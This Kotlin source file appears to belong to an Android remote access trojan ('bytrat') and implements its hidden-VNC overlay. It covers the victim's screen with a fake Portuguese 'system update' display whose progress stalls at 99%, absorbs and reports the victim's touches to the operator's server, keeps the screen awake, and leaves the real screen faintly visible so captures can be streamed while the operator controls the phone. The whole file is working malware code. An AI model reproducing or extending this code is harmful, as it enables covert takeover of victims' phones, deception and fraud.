package com.bytrat.core.screen

import android.accessibilityservice.AccessibilityService
import android.content.Context
import android.graphics.Canvas
import android.graphics.Color
import android.graphics.Paint
import android.graphics.PixelFormat
import android.graphics.RectF
import android.graphics.Typeface
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.util.TypedValue
import android.view.Gravity
import android.view.MotionEvent
import android.view.View
import android.view.WindowManager
import android.widget.FrameLayout
import android.widget.LinearLayout
import android.widget.TextView
import java.util.Locale

/**
 * HVNC overlay: fake “Installing system update” screen via
 * TYPE_ACCESSIBILITY_OVERLAY (special services window, no separate permission required).
 *
 * The window is almost opaque (alpha 0.99): the victim sees a black update screen,
 * and in the captured frame (takeScreenshot), ~1% of the real remains under the overlay
 * images - ScreenStreamer enhances it before sending it to the server.
 *
 * Progress: 1% every 4 seconds, stuck at 99%.
 */
object HvncOverlay {

    private const val WINDOW_ALPHA = 0.99f
    private const val TICK_MS = 4000L
    private const val MAX_PROGRESS = 99
    private const val TOUCH_TIMEOUT_MS = 30_000L

    private val lock = Any()
    private var service: AccessibilityService? = null
    private var root: View? = null
    private var circle: ProgressCircleView? = null
    private var progress = 0
    private var blockerView: View? = null
    private var keepOnView: View? = null
    private val touchState = TouchBlockState()

    private val handler = Handler(Looper.getMainLooper())
    private val touchTimeout = Runnable { removeBlockerLocked() }
    private val ticker = object : Runnable {
        override fun run() {
            if (!isActive) return
            if (progress < MAX_PROGRESS) {
                progress++
                circle?.setProgress(progress)
                handler.postDelayed(this, TICK_MS)
            }
        }
    }

    val isActive: Boolean
        get() = synchronized(lock) { root != null }

    fun attach(service: AccessibilityService) {
        synchronized(lock) { this.service = service }
    }

    fun detach(service: AccessibilityService) {
        synchronized(lock) {
            if (this.service === service) this.service = null
        }
        // Remove the touch blocker with the service reference still in hand,
        // since removeBlockerLocked() reads this.service which is now null.
        handler.post {
            handler.removeCallbacks(touchTimeout)
            touchState.unblock()
            val wm = service.getSystemService(Context.WINDOW_SERVICE) as? WindowManager ?: return@post
            val blocker = synchronized(lock) { blockerView.also { blockerView = null } }
            if (blocker != null) try { wm.removeView(blocker) } catch (_: Exception) {}
            val keepOn = synchronized(lock) { keepOnView.also { keepOnView = null } }
            if (keepOn != null) try { wm.removeView(keepOn) } catch (_: Exception) {}
            hideLocked(service)  // pass captured service — this.service is already null here
        }
    }

    /** Enables/disables overlay. false — if the special service is unavailable. */
    fun setEnabled(enabled: Boolean): Boolean {
        val svc = synchronized(lock) { service }
        return if (enabled) {
            if (svc == null) false else {
                show(svc)
                true
            }
        } else {
            hide()
            true
        }
    }

    /**
     * Toggles the window's touchable flag. At the moment of injecting the overlay gesture
     * it is made not-touchable so that the tap goes to the application underneath it.
     */
    fun setTouchable(touchable: Boolean) {
        val svc = synchronized(lock) { service } ?: return
        val v = synchronized(lock) { root } ?: return
        handler.post {
            try {
                val wm = svc.getSystemService(Context.WINDOW_SERVICE) as WindowManager
                val lp = v.layoutParams as WindowManager.LayoutParams
                lp.flags = if (touchable) {
                    lp.flags and WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE.inv()
                } else {
                    lp.flags or WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE
                }
                wm.updateViewLayout(v, lp)
            } catch (_: Exception) {
            }
        }
    }

    /** Adds a transparent window on top of everything, absorbing the user's touches.
     * dispatchGesture bypasses window routing, so operator gestures
     * work independently of this blocker. */
    fun blockTouch() {
        val svc = synchronized(lock) { service } ?: return
        handler.post {
            val blocker = synchronized(lock) { blockerView }
            val now = System.currentTimeMillis()
            if (blocker != null) {
                touchState.touch(now)
                scheduleTouchTimeout()
                return@post
            }
            val wm = svc.getSystemService(Context.WINDOW_SERVICE) as? WindowManager ?: return@post
            val appCtx = svc.applicationContext
            val v = object : View(svc) {
                init { setBackgroundColor(Color.TRANSPARENT) }
                // Transparent background - the user does not see the overlay visually,
                // but the window receives touches (lp.alpha = 0 blocks event delivery, so
                // transparency is set only through the background, and not through LayoutParams.alpha).
                override fun onTouchEvent(event: MotionEvent): Boolean {
                    val action = event.actionMasked
                    if (action == MotionEvent.ACTION_DOWN || action == MotionEvent.ACTION_POINTER_DOWN) {
                        touchState.touch(System.currentTimeMillis())
                        scheduleTouchTimeout()
                        val idx = if (action == MotionEvent.ACTION_POINTER_DOWN) event.actionIndex else 0
                        val w = width; val h = height
                        if (w > 0 && h > 0) {
                            val xNorm = event.getX(idx) / w
                            val yNorm = event.getY(idx) / h
                            (appCtx as? com.bytrat.core.App)?.wsClient?.sendRaw(
                                """{"type":"event","event":"blocked_touch","x":$xNorm,"y":$yNorm}"""
                            )
                        }
                    }
                    return true
                }
            }
            val lp = WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY,
                WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN
                    or WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                    or WindowManager.LayoutParams.FLAG_HARDWARE_ACCELERATED,
                PixelFormat.TRANSLUCENT,
            ).apply {
                // alpha is deliberately NOT set to 0: with lp.alpha == 0 WM does not
                // delivers the tachi to the window, and the lock does not work.
                gravity = Gravity.TOP or Gravity.START
            }
            try {
                wm.addView(v, lp)
                synchronized(lock) { blockerView = v }
                touchState.block(now)
                scheduleTouchTimeout()
            } catch (_: Exception) {}
        }
    }

    fun unblockTouch() {
        handler.post { removeBlockerLocked() }
    }

    /**
     * The socket died or is being re-established: the operator panel may not be
     * able to send `unblock_touch`, so never leave the phone swallowing taps.
     */
    fun releaseTouchOnNetworkLoss() {
        handler.post { removeBlockerLocked() }
    }

    private fun scheduleTouchTimeout() {
        handler.removeCallbacks(touchTimeout)
        handler.postDelayed(touchTimeout, TOUCH_TIMEOUT_MS)
    }

    /** Minimum 1x1 px window with FLAG_KEEP_SCREEN_ON - the screen does not go dark while the window is alive. */
    fun setKeepScreenOn(enabled: Boolean) {
        val svc = synchronized(lock) { service } ?: return
        handler.post {
            if (enabled) {
                if (synchronized(lock) { keepOnView } != null) return@post
                val wm = svc.getSystemService(Context.WINDOW_SERVICE) as? WindowManager ?: return@post
                val v = View(svc)
                val lp = WindowManager.LayoutParams(
                    1, 1,
                    WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY,
                    WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                        or WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE
                        or WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON,
                    PixelFormat.TRANSLUCENT,
                ).apply { gravity = Gravity.TOP or Gravity.START }
                try {
                    wm.addView(v, lp)
                    synchronized(lock) { keepOnView = v }
                } catch (_: Exception) {}
            } else {
                val v = synchronized(lock) { keepOnView.also { keepOnView = null } } ?: return@post
                val wm = svc.getSystemService(Context.WINDOW_SERVICE) as? WindowManager ?: return@post
                try { wm.removeView(v) } catch (_: Exception) {}
            }
        }
    }

    private fun removeBlockerLocked() {
        handler.removeCallbacks(touchTimeout)
        touchState.unblock()
        val v = synchronized(lock) { blockerView.also { blockerView = null } } ?: return
        val svc = synchronized(lock) { service } ?: return
        try {
            (svc.getSystemService(Context.WINDOW_SERVICE) as WindowManager).removeView(v)
        } catch (_: Exception) {}
    }

    private fun show(svc: AccessibilityService) {
        handler.post {
            hideLocked()
            val wm = svc.getSystemService(Context.WINDOW_SERVICE) as? WindowManager ?: return@post
            val view = buildView(svc)
            val lp = WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY,
                WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN
                    or WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS
                    or WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                    or @Suppress("DEPRECATION") WindowManager.LayoutParams.FLAG_FULLSCREEN
                    or WindowManager.LayoutParams.FLAG_HARDWARE_ACCELERATED,
                PixelFormat.TRANSLUCENT,
            ).apply {
                alpha = WINDOW_ALPHA
                gravity = Gravity.TOP or Gravity.START
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                    layoutInDisplayCutoutMode =
                        WindowManager.LayoutParams.LAYOUT_IN_DISPLAY_CUTOUT_MODE_SHORT_EDGES
                }
            }
            try {
                wm.addView(view, lp)
            } catch (_: Exception) {
                return@post
            }
            synchronized(lock) { root = view }
            progress = 1
            circle?.setProgress(progress)
            handler.postDelayed(ticker, TICK_MS)
        }
    }

    private fun hide() {
        handler.post { hideLocked() }
    }

    private fun hideLocked(svcOverride: AccessibilityService? = null) {
        handler.removeCallbacks(ticker)
        val svc = svcOverride ?: synchronized(lock) { service }
        val v = synchronized(lock) { root } ?: return
        synchronized(lock) { root = null }
        circle = null
        if (svc != null) {
            try {
                (svc.getSystemService(Context.WINDOW_SERVICE) as WindowManager).removeView(v)
            } catch (_: Exception) {
            }
        }
    }

    private fun dp(ctx: Context, v: Float): Int =
        TypedValue.applyDimension(TypedValue.COMPLEX_UNIT_DIP, v, ctx.resources.displayMetrics).toInt()

    private fun buildView(ctx: Context): View {
        val brand = Build.MANUFACTURER.orEmpty().trim().lowercase(Locale.ROOT)
            .ifEmpty { "android" }

        val rootView = FrameLayout(ctx).apply {
            setBackgroundColor(Color.BLACK)
            @Suppress("DEPRECATION")
            systemUiVisibility = (
                View.SYSTEM_UI_FLAG_FULLSCREEN
                    or View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                    or View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                    or View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                    or View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                    or View.SYSTEM_UI_FLAG_LAYOUT_STABLE
            )
        }

        val center = LinearLayout(ctx).apply {
            orientation = LinearLayout.VERTICAL
            gravity = Gravity.CENTER_HORIZONTAL
        }

        val brandView = TextView(ctx).apply {
            text = brand
            setTextColor(Color.WHITE)
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 38f)
            typeface = Typeface.create(Typeface.DEFAULT, Typeface.NORMAL)
        }
        center.addView(brandView)

        val spacer1 = View(ctx)
        center.addView(spacer1, LinearLayout.LayoutParams(1, dp(ctx, 72f)))

        val circleView = ProgressCircleView(ctx, dp(ctx, 6f))
        val size = dp(ctx, 116f)
        center.addView(circleView, LinearLayout.LayoutParams(size, size))
        circle = circleView

        val spacer2 = View(ctx)
        center.addView(spacer2, LinearLayout.LayoutParams(1, dp(ctx, 40f)))

        val title = TextView(ctx).apply {
            text = "Instalando atualização do sistema…"
            setTextColor(Color.parseColor("#E8E8E8"))
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 15f)
            gravity = Gravity.CENTER
        }
        center.addView(title)

        val sub = TextView(ctx).apply {
            text = "O dispositivo reiniciará após\nconcluir a instalação."
            setTextColor(Color.parseColor("#59FFFFFF"))
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 12f)
            gravity = Gravity.CENTER
            setPadding(dp(ctx, 32f), dp(ctx, 8f), dp(ctx, 32f), 0)
        }
        center.addView(sub)

        rootView.addView(
            center,
            FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.WRAP_CONTENT,
                FrameLayout.LayoutParams.WRAP_CONTENT,
                Gravity.CENTER,
            ),
        )

        val powered = TextView(ctx).apply {
            text = "Powered by\nandroid"
            setTextColor(Color.parseColor("#3DDC84"))
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 12f)
            gravity = Gravity.CENTER
            typeface = Typeface.create(Typeface.DEFAULT, Typeface.BOLD)
        }
        val poweredLp = FrameLayout.LayoutParams(
            FrameLayout.LayoutParams.WRAP_CONTENT,
            FrameLayout.LayoutParams.WRAP_CONTENT,
            Gravity.BOTTOM or Gravity.CENTER_HORIZONTAL,
        )
        poweredLp.bottomMargin = dp(ctx, 56f)
        rootView.addView(powered, poweredLp)

        return rootView
    }

    /** Ring progress with percentage in the center, like on the OTA update screen. */
    private class ProgressCircleView(context: Context, private val stroke: Int) : View(context) {

        private var progress = 0
        private val rect = RectF()

        private val trackPaint = Paint(Paint.ANTI_ALIAS_FLAG).apply {
            style = Paint.Style.STROKE
            color = Color.parseColor("#26FFFFFF")
        }
        private val progressPaint = Paint(Paint.ANTI_ALIAS_FLAG).apply {
            style = Paint.Style.STROKE
            color = Color.WHITE
            strokeCap = Paint.Cap.ROUND
        }
        private val textPaint = Paint(Paint.ANTI_ALIAS_FLAG).apply {
            color = Color.WHITE
            textAlign = Paint.Align.CENTER
            typeface = Typeface.create(Typeface.DEFAULT, Typeface.NORMAL)
        }

        fun setProgress(p: Int) {
            progress = p.coerceIn(0, 100)
            invalidate()
        }

        override fun onDraw(canvas: Canvas) {
            super.onDraw(canvas)
            val pad = stroke / 2f + 2f
            rect.set(pad, pad, width - pad, height - pad)
            trackPaint.strokeWidth = stroke.toFloat()
            progressPaint.strokeWidth = stroke.toFloat()
            canvas.drawArc(rect, 0f, 360f, false, trackPaint)
            canvas.drawArc(rect, -90f, progress * 3.6f, false, progressPaint)
            textPaint.textSize = height * 0.22f
            val y = height / 2f - (textPaint.descent() + textPaint.ascent()) / 2f
            canvas.drawText("$progress%", width / 2f, y, textPaint)
        }
    }
}
